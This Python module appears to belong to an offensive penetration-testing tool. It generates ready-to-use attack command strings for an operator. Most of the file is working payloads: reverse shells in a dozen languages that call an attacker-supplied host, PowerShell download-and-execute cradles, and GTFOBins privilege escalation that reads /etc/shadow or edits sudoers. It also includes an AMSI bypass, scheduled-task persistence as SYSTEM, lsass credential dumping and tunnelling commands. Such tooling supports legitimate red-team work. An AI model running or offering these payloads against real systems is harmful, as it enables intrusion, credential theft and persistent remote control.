"""
tricks — the offensive cheat-sheet engine (v8.0).

Athena already records findings and proposes commands, but on a real engagement
the operator reaches for the same fifteen things over and over: reverse-shell
one-liners for the exact service in front of them, GTFOBins entries for a SUID
binary they just found, WinPEAS/LOLBAS equivalents on Windows, the right
Nuclei template shape, the exact Hashcat mode, the exact Impacket invocation.

`capability_probe` reveals THROUGH the `y/n` gate which part of the Kali arsenal
is actually installed and usable right now (never runs a scan, never touches a
target).

Everything is deterministic, local, stdlib-only, and builds strings/plans —
none of these functions executes anything against a target.  Every suggested
command bootstraps a listener or fires a payload, so the operator still sends
it through Athena's `y/n` gate.
"""

from __future__ import annotations

import os
import re
import shutil
from typing import Any

# ═════════════════════════════════════════════════════════════════════
# Reverse shells — quick reference, one place to pick from
# ═════════════════════════════════════════════════════════════════════

def _q(s: str) -> str:
    s = (s or "").strip()
    return s.replace("'", "")


_SHELLS: dict[str, list[dict[str, str]]] = {
    "bash": [
        {"payload": "bash -i >& /dev/tcp/{host}/{port} 0>&1",
         "note": "needs bash + /dev/tcp"},
        {"payload": "/bin/bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'",
         "note": "quoted — survives a php/system() wrapper"},
        {"payload": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {host} {port} >/tmp/f",
         "note": "no /dev/tcp needed (nc + mkfifo)"},
        {"payload": "bash -c \"bash -i >& /dev/tcp/{host}/{port} 0>&1\"",
         "note": "double-quoted for JSON/JS sinks"},
    ],
    "nc": [
        {"payload": "nc -e /bin/bash {host} {port}", "note": "classic (GNU/BusyBox nc)"},
        {"payload": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {host} {port} >/tmp/f",
         "note": "works when -e is disabled"},
        {"payload": "nc.traditional -e /bin/bash {host} {port}", "note": "Debian nc.traditional"},
        {"payload": "ncat --exec /bin/bash {host} {port}", "note": "ncat"},
    ],
    "python": [
        {"payload": "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{host}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")'",
         "note": "python3, clean tty"},
        {"payload": "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{host}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
         "note": "python2, /bin/sh"},
    ],
    "php": [
        {"payload": "php -r '$sock=fsockopen(\"{host}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
         "note": "php fsockopen"},
        {"payload": "php -r '$s=fsockopen(\"{host}\",{port});system(\"bash -c \\\"bash -i >& /dev/tcp/{host}/{port} 0>&1\\\"\");'",
         "note": "fallback"},
    ],
    "perl": [
        {"payload": "perl -e 'use Socket;$i=\"{host}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
         "note": "perl reverse shell"},
    ],
    "ruby": [
        {"payload": "ruby -rsocket -e'f=TCPSocket.open(\"{host}\",{port}).to_i;exec sprintf(\"/bin/bash -i <&%d >&%d 2>&%d\",f,f,f)'",
         "note": "ruby"},
        {"payload": "ruby -rsocket -e'exit if fork;c=TCPSocket.new(\"{host}\",{port});loop{c.gets;system(\"#{c.gets} 2>&1\");c.puts \"\"}'",
         "note": "ruby dumb shell"},
    ],
    "powershell": [
        {"payload": "$client = New-Object System.Net.Sockets.TCPClient(\"{host}\",{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()",
         "note": "raw PowerShell tcp client"},
        {"payload": "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$x=(iex $d 2>&1|Out-String);$x2=$x+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($x2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"",
         "note": "one-liner"},
        {"payload": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"IEX (New-Object System.Net.WebClient).DownloadString('http://{host}:{http_port}/shell.ps1')\"",
         "note": "download cradle — host the script yourself"},
    ],
    "socat": [
        {"payload": "socat TCP:{host}:{port} EXEC:/bin/bash",
         "note": "socat on target (interactive)"},
        {"payload": "socat TCP:{host}:{port} EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane",
         "note": "socat full tty"},
    ],
    "java": [
        {"payload": "Runtime r = Runtime.getRuntime(); Process p = r.exec(new String[]{\"/bin/bash\",\"-c\",\"bash -i >& /dev/tcp/{host}/{port} 0>&1\"}); p.waitFor(); System.out.println(new String(p.getInputStream().readAllBytes()));",
         "note": "java Runtime.exec"},
    ],
    "lua": [
        {"payload": "lua -e \"require('socket').connect('{host}','{port}').read('*l')\"",
         "note": "minimal lua check"},
    ],
    "node": [
        {"payload": "(function(){var net=require('net');var cp=require('child_process');var sh=cp.spawn('/bin/sh',[]);var client=new net.Socket();client.connect({port},'{host}',function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});})();",
         "note": "node reverse shell"},
    ],
    "telnet": [
        {"payload": "telnet {host} {port} | /bin/bash | telnet {host} {port}",
         "note": "dumb telnet loop"},
    ],
}


def revshell(host: str = "", port: int | str = 4444, lang: str = "bash",
             list_all: bool = False) -> dict[str, Any]:
    """Return reverse-shell one-liners for a given language/attack host.

    lang: bash|nc|python|php|perl|ruby|powershell|socat|java|lua|node|telnet|all
    Set list_all=True to list every language without substituting host/port.
    """
    if list_all:
        return {"ok": True, "languages": sorted(_SHELLS), "listener": "nc -lvnp 4444"}
    lang = (lang or "bash").strip().lower()
    if lang not in _SHELLS:
        near = [k for k in _SHELLS if lang in k]
        return {"ok": False, "error": f"unknown language {lang!r}",
                "suggest": near or sorted(_SHELLS)}
    h = _q(str(host)) or "LHOST"
    p = str(port or 4444)
    out = []
    for row in _SHELLS[lang]:
        s = row["payload"].replace("{host}", h).replace("{port}", p)
        s = s.replace("{http_port}", str(port or 8000))
        out.append({"payload": s, "note": row["note"]})
    return {
        "ok": True,
        "language": lang,
        "host": h,
        "port": p,
        "payloads": out,
        "listener": f"rlwrap nc -lvnp {p}",
        "operator_hint": "Start your listener FIRST.  Then send one payload through Athena's y/n gate.",
    }



# ═════════════════════════════════════════════════════════════════════
# GTFOBins — local privilege escalation by binary (Linux/Unix)
# ═════════════════════════════════════════════════════════════════════

# binary -> list of ways it can be abused, each with the exact shell incantation
# (built with the SUID/sudo prefix the operator needs: `sudo bin` or `./bin`).
_GTFO: dict[str, list[dict[str, str]]] = {
    "bash": [
        {"how": "shell", "cmd": "{bin}", "note": "SUID bash drops privs by default; use `bash -p`"},
        {"how": "shell", "cmd": "{bin} -p", "note": "preserve EUID (works for SUID bash)"},
    ],
    "sh": [{"how": "shell", "cmd": "{bin}", "note": "sh is usually a link to dash — try bash -p"}],
    "dash": [{"how": "shell", "cmd": "{bin} -p", "note": "dash -p keeps euid"}],
    "env": [
        {"how": "shell", "cmd": "{bin} /bin/sh", "note": "env inherits SUID"},
        {"how": "shell", "cmd": "{bin} /bin/sh -p", "note": "with -p"},
    ],
    "vi": [
        {"how": "shell", "cmd": "{bin} -c ':!/bin/sh'", "note": "ex inside vi"},
        {"how": "shell", "cmd": "{bin} -c ':py3 import os; os.system(\"/bin/sh\")'", "note": "if vim -python3"},
    ],
    "vim": [
        {"how": "shell", "cmd": "{bin} -c ':!/bin/sh'", "note": "ex inside vim"},
        {"how": "shell", "cmd": "{bin} -c ':python3 import os; os.system(\"/bin/sh\")'"},
        {"how": "read", "cmd": "{bin} -c ':e /etc/shadow'", "note": "file read with EUID"},
    ],
    "less": [
        {"how": "shell", "cmd": "{bin} /etc/passwd  #  then type: !/bin/sh", "note": "! escapes to shell"},
        {"how": "read", "cmd": "{bin} /etc/shadow", "note": "read arbitrary file"},
    ],
    "more": [{"how": "shell", "cmd": "{bin} /etc/passwd  #  then type: !/bin/sh"}],
    "find": [
        {"how": "shell", "cmd": "{bin} . -exec /bin/sh -p \\; -quit", "note": "SUID find -exec"},
        {"how": "shell", "cmd": "sudo {bin} . -exec /bin/sh \\; -quit", "note": "sudo find -exec (drops to root directly)"},
    ],
    "awk": [
        {"how": "shell", "cmd": "{bin} 'BEGIN {system(\"/bin/sh\")}'", "note": "awk system()"},
        {"how": "shell", "cmd": "sudo {bin} 'BEGIN {system(\"/bin/sh\")}'"},
    ],
    "nawk": [{"how": "shell", "cmd": "{bin} 'BEGIN {system(\"/bin/sh\")}'"}],
    "mawk": [{"how": "shell", "cmd": "{bin} 'BEGIN {system(\"/bin/sh\")}'"}],
    "gawk": [{"how": "shell", "cmd": "{bin} 'BEGIN {system(\"/bin/sh\")}'"}],
    "python": [{"how": "shell", "cmd": "{bin} -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'", "note": "if SUID python — keep EUID"}],
    "python2": [{"how": "shell", "cmd": "{bin} -c 'import os; os.system(\"/bin/sh\")'"}],
    "python3": [{"how": "shell", "cmd": "{bin} -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"}],
    "perl": [{"how": "shell", "cmd": "{bin} -e 'exec \"/bin/sh\";'", "note": "perl"}],
    "ruby": [{"how": "shell", "cmd": "{bin} -e 'exec \"/bin/sh\"'"}],
    "php": [{"how": "shell", "cmd": "{bin} -r 'system(\"/bin/sh\");'"}],
    "node": [{"how": "shell", "cmd": "{bin} -e 'require(\"child_process\").spawn(\"/bin/sh\", {stdio:\"inherit\"})'"}],
    "lua": [{"how": "shell", "cmd": "{bin} -e 'os.execute(\"/bin/sh\")'"}],
    "tar": [
        {"how": "shell", "cmd": "{bin} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh", "note": "tar checkpoint-action"},
        {"how": "read", "cmd": "{bin} cf /dev/null /etc/shadow", "note": "archive arbitrary file"},
    ],
    "zip": [{"how": "shell", "cmd": "{bin} /tmp/x.zip /etc/passwd -T --unzip-command=\"sh -c /bin/sh\"", "note": "zip -T unzip-command"}],
    "docker": [{"how": "shell", "cmd": "sudo {bin} run -v /:/mnt --rm -it alpine chroot /mnt sh", "note": "docker run as root"}],
    "cp": [
        {"how": "write", "cmd": "{bin} --parents /etc/passwd /tmp/x  #  then edit /tmp/etc/passwd", "note": "SUID cp writes anywhere"},
        {"how": "shell", "cmd": "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash && /tmp/rootbash -p", "note": "SUID cp -> copy bash; needs setuid preserved"},
    ],
    "mv": [{"how": "write", "cmd": "{bin} /etc/passwd /tmp/x  #  overwrite paths with SUID mv"}],
    "cat": [{"how": "read", "cmd": "{bin} /etc/shadow", "note": "read root files"}],
    "head": [{"how": "read", "cmd": "{bin} -n 100 /etc/shadow"}],
    "tail": [{"how": "read", "cmd": "{bin} -n 100 /etc/shadow"}],
    "nano": [{"how": "shell", "cmd": "{bin} /tmp/x  #  Ctrl+R then Ctrl+X  ->  /bin/sh"}],
    "ed": [{"how": "shell", "cmd": "{bin}  #  !/bin/sh"}],
    "nmap": [{"how": "shell", "cmd": "{bin} --interactive  #  !sh"}],
    "gdb": [{"how": "shell", "cmd": "{bin} -nx -ex 'python import os; os.execl(\"/bin/sh\", \"sh\")' -ex quit"}],
    "git": [{"how": "shell", "cmd": "sudo {bin} -p help config  #  then: !/bin/sh"}],
    "man": [{"how": "shell", "cmd": "{bin} man  #  then: !/bin/sh"}],
    "crontab": [{"how": "shell", "cmd": "sudo {bin} -e  #  edit with an editor that spawns a shell"}],
    "tee": [{"how": "write", "cmd": "{bin} -a /etc/sudoers  #  append a NOPASSWD line via stdin"}],
    "chmod": [{"how": "shell", "cmd": "{bin} +s /bin/bash  #  then /bin/bash -p", "note": "SUID chmod"}],
    "chown": [{"how": "shell", "cmd": "{bin} root:root /tmp/x  #  arbitrary owner change"}],
    "mount": [{"how": "shell", "cmd": "{bin} -t tmpfs tmpfs /mnt  #  bind-mount /bin/sh into a SUID copy"}],
    "umount": [{"how": "shell", "cmd": "{bin} /mnt  #  mount -l dereferences; pair with mount"}],
    "rsync": [{"how": "shell", "cmd": "{bin} -e 'sh -c /bin/sh' src dst"}],
    "xargs": [{"how": "shell", "cmd": "{bin} -a /dev/null /bin/sh", "note": "SUID xargs runs a command"}],
    "ssh": [{"how": "shell", "cmd": "sudo {bin} -o ProxyCommand=';sh 0<&2 1>&2' x", "note": "sudo ssh ProxyCommand"}],
    "service": [{"how": "shell", "cmd": "sudo {bin} ../../bin/sh  #  any service name with a shell suffix"}],
    "systemctl": [{"how": "shell", "cmd": "sudo {bin} list-units  #  then run a unit with ExecStart=/bin/sh"}],
    "journalctl": [{"how": "shell", "cmd": "sudo {bin} /bin/sh  #  pagers can escape"}],
    "ld.so": [{"how": "shell", "cmd": "{bin} --preload /tmp/evil.so  #  custom shared-object constructor"}],
    "ld.so.1": [{"how": "shell", "cmd": "{bin} --preload /tmp/evil.so"}],
    "base64": [{"how": "read", "cmd": "{bin} /etc/shadow", "note": "read root files"}],
    "taskset": [{"how": "read", "cmd": "{bin} 1 /bin/cat /etc/shadow"}],
    "time": [{"how": "shell", "cmd": "{bin} /bin/sh  #  time -p /bin/sh"}],
    "timeout": [{"how": "shell", "cmd": "{bin} 5 /bin/sh"}],
    "watch": [{"how": "shell", "cmd": "{bin} -x sh -c '/bin/sh'"}],
    "nohup": [{"how": "shell", "cmd": "{bin} /bin/sh"}],
    "setsid": [{"how": "shell", "cmd": "{bin} /bin/sh"}],
    "stdbuf": [{"how": "shell", "cmd": "{bin} /bin/sh"}],
    "nice": [{"how": "shell", "cmd": "{bin} /bin/sh"}],
    "ionice": [{"how": "shell", "cmd": "{bin} /bin/sh"}],
    "chroot": [{"how": "shell", "cmd": "{bin} / /bin/sh", "note": "sudo chroot / escapes cwd"}],
    "install": [{"how": "shell", "cmd": "{bin} -m 4755 /bin/sh /tmp/sh", "note": "install a SUID shell"}],
    "openssl": [{"how": "read", "cmd": "head /etc/shadow | openssl base64", "note": "read files via SUID openssl"}],
}


def gtfobin(binary: str = "", mode: str = "shell",
            sudo: bool = False) -> dict[str, Any]:
    """GTFOBins lookup: how to abuse a SUID/sudo binary for privesc.

    binary: basename or path, e.g. "vim" or "/usr/bin/find".
    mode  : shell|read|write|all
    sudo  : True builds `sudo <bin>` forms (default builds SUID-style paths).
    """
    name = os.path.basename((binary or "").strip()).lower()
    if not name:
        return {"ok": False, "error": "no binary name"}
    cands = [name]
    # Try progressively shorter version suffixes: python3.11 -> python3 -> python
    m = re.match(r"^([a-z0-9_.+-]+?)[0-9]+(\.[0-9]+)+$", name)
    if m and m.group(1):
        cands.append(re.sub(r"(\.[0-9]+)+$", "", name))    # python3.11 -> python3
    m2 = re.match(r"^([a-z0-9_.+-]+?)[0-9]+$", name)
    if m2 and m2.group(1) not in cands:
        cands.append(m2.group(1))
    m3 = re.match(r"^([a-z0-9_.+-]+?)[0-9]+(\.[0-9]+)?$", name)
    if m3 and m3.group(1) not in cands:
        cands.append(m3.group(1))
    for c in list(cands):
        if c.endswith(".exe"):
            cands.append(c[:-4])
    rows = None
    used = name
    for c in cands:
        if c in _GTFO:
            rows = _GTFO[c]
            used = c
            break
    if rows is None:
        near = [k for k in _GTFO if name[:3] in k][:6]
        return {"ok": False, "error": f"no GTFOBins entry for {name!r}",
                "hint": "check https://gtfobins.github.io/#" + name,
                "suggest": near}
    mode = (mode or "shell").lower()
    out = []
    for row in rows:
        if mode != "all" and row["how"] != mode:
            continue
        prefix = "sudo " if sudo else "./"
        cmd = row["cmd"].replace("{bin}", prefix + used)
        out.append({"how": row["how"], "cmd": cmd,
                    "note": row.get("note", "")})
    if not out and mode != "all":
        return {"ok": True, "binary": used, "mode": mode, "entries": [],
                "hint": f"no {mode} recipe; available: "
                        + ", ".join(sorted({r['how'] for r in rows}))}
    return {"ok": True, "binary": used, "mode": mode, "entries": out,
            "source": "gtfobins.github.io"}


# ═════════════════════════════════════════════════════════════════════
# LOLBAS / Windows — the operator needs them even on a Linux box
# ═════════════════════════════════════════════════════════════════════

_LOL: dict[str, list[dict[str, str]]] = {
    "powershell": [
        {"how": "download", "cmd": "powershell -NoP -NonI -W Hidden -Exec Bypass IEX (New-Object Net.WebClient).DownloadString('http://{host}/a.ps1')"},
        {"how": "shell", "cmd": "powershell -NoP -NonI -Exec Bypass -Command \"$sm=(New-Object Net.Sockets.TCPClient('{host}',{port})).GetStream();[byte[]]$b=0..65535|%{0};while(($i=$sm.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$st=(iex $d 2>&1|Out-String);$st2=$st+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($st2);$sm.Write($sb,0,$sb.Length);$sm.Flush()}\""},
        {"how": "bypass", "cmd": "powershell -ExecutionPolicy Bypass -File .\\script.ps1"},
        {"how": "amsi", "cmd": "powershell -command \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\""},
    ],
    "certutil": [
        {"how": "download", "cmd": "certutil -urlcache -split -f http://{host}/file.exe C:\\Windows\\Temp\\file.exe"},
        {"how": "encode", "cmd": "certutil -encode payload.exe payload.b64"},
        {"how": "decode", "cmd": "certutil -decode payload.b64 payload.exe"},
    ],
    "bitsadmin": [
        {"how": "download", "cmd": "bitsadmin /transfer job /download /priority high http://{host}/file.exe C:\\Windows\\Temp\\file.exe"},
    ],
    "curl": [{"how": "download", "cmd": "curl http://{host}/file.exe -o C:\\Windows\\Temp\\file.exe"}],
    "wget": [{"how": "download", "cmd": "wget http://{host}/file.exe -O C:\\Windows\\Temp\\file.exe"}],
    "mshta": [{"how": "download", "cmd": "mshta http://{host}/a.hta"},
              {"how": "execute", "cmd": "mshta javascript:alert(1);close()"}],
    "rundll32": [{"how": "execute", "cmd": "rundll32 C:\\Windows\\System32\\rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write();alert(1)"}],
    "regsvr32": [{"how": "download", "cmd": "regsvr32 /s /n /u /i:http://{host}/file.sct scrobj.dll"}],
    "wmic": [{"how": "spawn", "cmd": "wmic process call create calc.exe"}],
    "schtasks": [{"how": "persist", "cmd": "schtasks /create /tn upd /tr \"powershell -NoP -c 'IEX(New-Object Net.WebClient).DownloadString(\\\"http://{host}/a.ps1\\\")'\" /sc minute /mo 5 /ru SYSTEM"}],
    "mimikatz": [{"how": "dump", "cmd": "sekurlsa::logonpasswords"}],
    "procdump": [{"how": "dump", "cmd": "procdump64.exe -accepteula -ma lsass.exe lsass.dmp"}],
    "rubeus": [{"how": "kerberos", "cmd": "Rubeus.exe kerberoast /outfile:hashes.txt"},
                {"how": "kerberos", "cmd": "Rubeus.exe asreproast /outfile:hashes.txt"}],
    "certipy": [{"how": "adcs", "cmd": "certipy-ad find -u user -p pass -dc-ip {host} -stdout"},
                {"how": "adcs", "cmd": "certipy-ad req -u user -p pass -ca 'CA' -template 'User' -dc-ip {host}"}],
}


def lolbin(tool: str = "", host: str = "LHOST", port: int | str = 4444) -> dict[str, Any]:
    """Windows LOLBAS cheat-sheet.  tool: powershell|certutil|mshta|regsvr32|...
    """
    t = (tool or "").strip().lower()
    if not t:
        return {"ok": True, "tools": sorted(_LOL)}
    if t not in _LOL:
        near = [k for k in _LOL if t in k]
        return {"ok": False, "error": f"no LOLBAS entry for {t!r}", "suggest": near}
    h = _q(str(host)) or "LHOST"
    outp = []
    for row in _LOL[t]:
        cmd = row["cmd"].replace("{host}", h).replace("{port}", str(port))
        outp.append({"how": row["how"], "cmd": cmd})
    return {"ok": True, "tool": t, "entries": outp,
            "source": "lolbas-project.github.io"}


# ═════════════════════════════════════════════════════════════════════
# Hashcat modes — mapping hashid output to a cracking invocation
# ═════════════════════════════════════════════════════════════════════

_HASH_MODES: dict[str, dict[str, Any]] = {
    "md5":               {"mode": 0, "note": "raw MD5"},
    "sha1":              {"mode": 100, "note": "raw SHA1"},
    "sha256":            {"mode": 1400, "note": "raw SHA256"},
    "sha512":            {"mode": 1700, "note": "raw SHA512"},
    "ntlm":              {"mode": 1000, "note": "Windows NTLM"},
    "lm":                {"mode": 3000},
    "ntlmv1":            {"mode": 5500},
    "netntlmv2":         {"mode": 5600, "note": "NetNTLMv2 (responder)"},
    "krb5_tgs":          {"mode": 13100, "note": "Kerberoast TGS"},
    "krb5_asrep":        {"mode": 18200, "note": "AS-REP roast"},
    "bcrypt":            {"mode": 3200, "note": "bcrypt $2*$"},
    "sha512crypt":       {"mode": 1800, "note": "Linux /etc/shadow $6$"},
    "sha256crypt":       {"mode": 7400, "note": "Linux /etc/shadow $5$"},
    "md5crypt":          {"mode": 500, "note": "Linux /etc/shadow $1$"},
    "md5_apr1":          {"mode": 1600, "note": "Apache MD5 $apr1$"},
    "keccak256":         {"mode": 17400},
    "sha3_256":          {"mode": 17400},
    "mysql323":          {"mode": 200},
    "mysql41":           {"mode": 300},
    "mssql":             {"mode": 131, "note": "MSSQL 2012+"},
    "mssql05":           {"mode": 132},
    "wpa2":              {"mode": 22000, "note": "WPA2 (hccapx)"},
    "office2013":        {"mode": 9600},
    "pdf":               {"mode": 10500},
    "zip":               {"mode": 13600},
    "rar5":              {"mode": 13000},
    "sha256_jwt":        {"mode": 16500, "note": "JWT HS256"},
    "sha512_jwt":        {"mode": 16500},
}


def hash_mode(hashtype: str = "", wordlist: str = "/usr/share/wordlists/rockyou.txt",
              hash_file: str = "hash.txt", rules: str = "") -> dict[str, Any]:
    """Hashcat invocation for a cracked hashid name.  Accepts name aliases."""
    t = (hashtype or "").strip().lower().replace("-", "_").replace(" ", "_")
    if not t:
        return {"ok": True, "types": sorted(_HASH_MODES)}
    aliases = {
        "ntlmv2": "netntlmv2", "netntlm": "netntlmv2", "krb5tgs": "krb5_tgs",
        "krb5asrep": "krb5_asrep", "tgs": "krb5_tgs", "asrep": "krb5_asrep",
        "jwt": "sha256_jwt", "hs256": "sha256_jwt", "ipmi": "ntlm",
        "linux_sha512": "sha512crypt", "linux_sha256": "sha256crypt",
        "shadow_sha512": "sha512crypt", "ntlm_v1": "ntlmv1",
        "mssql2012": "mssql", "wpa": "wpa2", "7z": "zip",
    }
    key = aliases.get(t, t)
    if key not in _HASH_MODES:
        near = [k for k in _HASH_MODES if t in k or k in t][:6]
        return {"ok": False, "error": f"no hashcat mode for {t!r}", "suggest": near}
    m = int(_HASH_MODES[key]["mode"])
    cmd = f"hashcat -m {m} {hash_file} {wordlist} -O -w 3"
    if rules:
        cmd += f" -r {rules}"
    show = f"hashcat -m {m} {hash_file} --show"
    return {"ok": True, "type": key, **{k: v for k, v in _HASH_MODES[key].items()},
            "command": cmd, "show_cracked": show,
            "note": _HASH_MODES[key].get("note", "")}


# ═════════════════════════════════════════════════════════════════════
# Capability probe — what is installed in THIS host's arsenal right now
# ═════════════════════════════════════════════════════════════════════

_CRITICAL_TOOLS = (
    "nmap", "masscan", "rustscan", "whatweb", "curl", "nikto", "nuclei",
    "feroxbuster", "ffuf", "gobuster", "sqlmap", "searchsploit", "msfconsole",
    "msfvenom", "hydra", "hashcat", "john", "netexec", "nxc", "smbclient",
    "enum4linux", "smbmap", "rpcclient", "ldapsearch", "kerbrute",
    "impacket-GetNPUsers", "impacket-GetUserSPNs", "impacket-secretsdump",
    "evil-winrm", "linpeas.sh", "winpeas.exe", "bloodhound-python",
    "sshpass", "chisel", "socat", "proxychains4", "dnsrecon", "theHarvester",
    "amass", "subfinder", "gdb", "radare2", "checksec", "exiftool",
    "steghide", "binwalk", "volatility3", "tcpdump", "tshark", "responder",
)


def capability_probe(tools: list[str] | None = None) -> dict[str, Any]:
    """Report which tools are installed on THIS host right now.

    Never runs anything against a target — it only looks at PATH and the
    local box.  Lets the model shape its plan around the actual arsenal
    (missing tools come with a fallback) instead of proposing commands for
    tools that aren't there.
    """
    wanted = [t.strip() for t in (tools or _CRITICAL_TOOLS) if t and t.strip()]
    present: list[str] = []
    missing: list[str] = []
    for t in wanted:
        if shutil.which(t):
            present.append(t)
        elif t.endswith((".sh", ".exe")):
            local = os.path.isfile(os.path.expanduser(f"~/{t}")) or \
                os.path.isfile(f"./{t}") or \
                os.path.isfile(f"/tmp/{t}") or \
                os.path.isfile(f"/usr/share/peass/{t}")
            (present if local else missing).append(t)
        else:
            missing.append(t)

    reports: dict[str, Any] = {}
    reports["uid"] = os.getuid() if hasattr(os, "getuid") else None
    try:
        with open("/proc/sys/kernel/randomize_va_space") as f:
            reports["aslr"] = int(f.read().strip())
    except OSError:
        reports["aslr"] = None
    reports["awk"] = shutil.which("awk") or shutil.which("gawk") or shutil.which("mawk") or ""

    return {"ok": True, "present": present, "missing": missing,
            "installed_count": len(present),
            "missing_count": len(missing),
            "box": reports}


# ═════════════════════════════════════════════════════════════════════
# Comms — listener / relay / pivot one-liners for the C2 phase
# ═════════════════════════════════════════════════════════════════════

def comms(local: str = "", local_port: int | str = 4444,
          remote: str = "", remote_port: int | str = 8080,
          mode: str = "listener") -> dict[str, Any]:
    """Command-reference for listening, pivoting and tunnelling.

    mode: listener | pivot | tunnel | forward | relay | all
    """
    h, p = _q(str(local)) or "LHOST", str(local_port or 4444)
    r, rp = _q(str(remote)) or "RHOST", str(remote_port or 8080)
    modes = {
        "listener": [
            {"cmd": f"nc -lvnp {p}", "note": "plain listener (netcat)"},
            {"cmd": f"rlwrap nc -lvnp {p}", "note": "up-arrow history"},
            {"cmd": f"socat TCP-LISTEN:{p},reuseaddr,fork EXEC:/bin/bash,pty,stderr", "note": "socat full pty on connect"},
        ],
        "pivot": [
            {"cmd": f"socat TCP-LISTEN:{p},reuseaddr,fork TCP:{r}:{rp}", "note": "simple port forward"},
            {"cmd": f"ssh -N -L 127.0.0.1:{p}:{r}:{rp} user@{h}", "note": "local SSH forward"},
            {"cmd": f"ssh -N -D 1080 user@{h}", "note": "SOCKS proxy via ssh"},
            {"cmd": f"proxychains4 -q ssh user@{h}", "note": "route through the proxy"},
        ],
        "tunnel": [
            {"cmd": "chisel server -p 8000 --reverse", "note": "server side (attacker)"},
            {"cmd": f"chisel client http://{h}:8000 R:socks", "note": "client side (victim -> SOCKS)"},
            {"cmd": f"chisel client http://{h}:8000 R:{p}:127.0.0.1:{rp}", "note": "reverse port forward"},
            {"cmd": f"ligolo-ng proxy -selfcert -laddr 0.0.0.0:{p}", "note": "ligolo-ng proxy"},
        ],
        "forward": [
            {"cmd": f"ssh -N -L {p}:127.0.0.1:{rp} user@{h}", "note": "local forward"},
            {"cmd": f"ssh -N -R {rp}:127.0.0.1:{p} user@{h}", "note": "remote forward"},
            {"cmd": f"ssh -N -D 1080 user@{h}", "note": "dynamic (SOCKS) forward"},
        ],
        "relay": [
            {"cmd": f"nc -lvnp {p} -e /bin/bash", "note": "busybox nc reverse shell"},
            {"cmd": f"ncat -lvnp {p} -e /bin/bash --keep-open", "note": "ncat keep-alive"},
            {"cmd": f"socat TCP-LISTEN:{p},reuseaddr,fork EXEC:\"/bin/bash -li\",pty,stderr,setsid,sigint,sane", "note": "socat full tty"},
        ],
    }
    mode = (mode or "listener").lower()
    if mode == "all":
        return {"ok": True, "modes": modes}
    if mode not in modes:
        return {"ok": False, "error": f"unknown mode {mode!r}", "suggest": list(modes)}
    return {"ok": True, "mode": mode, "commands": modes[mode]}
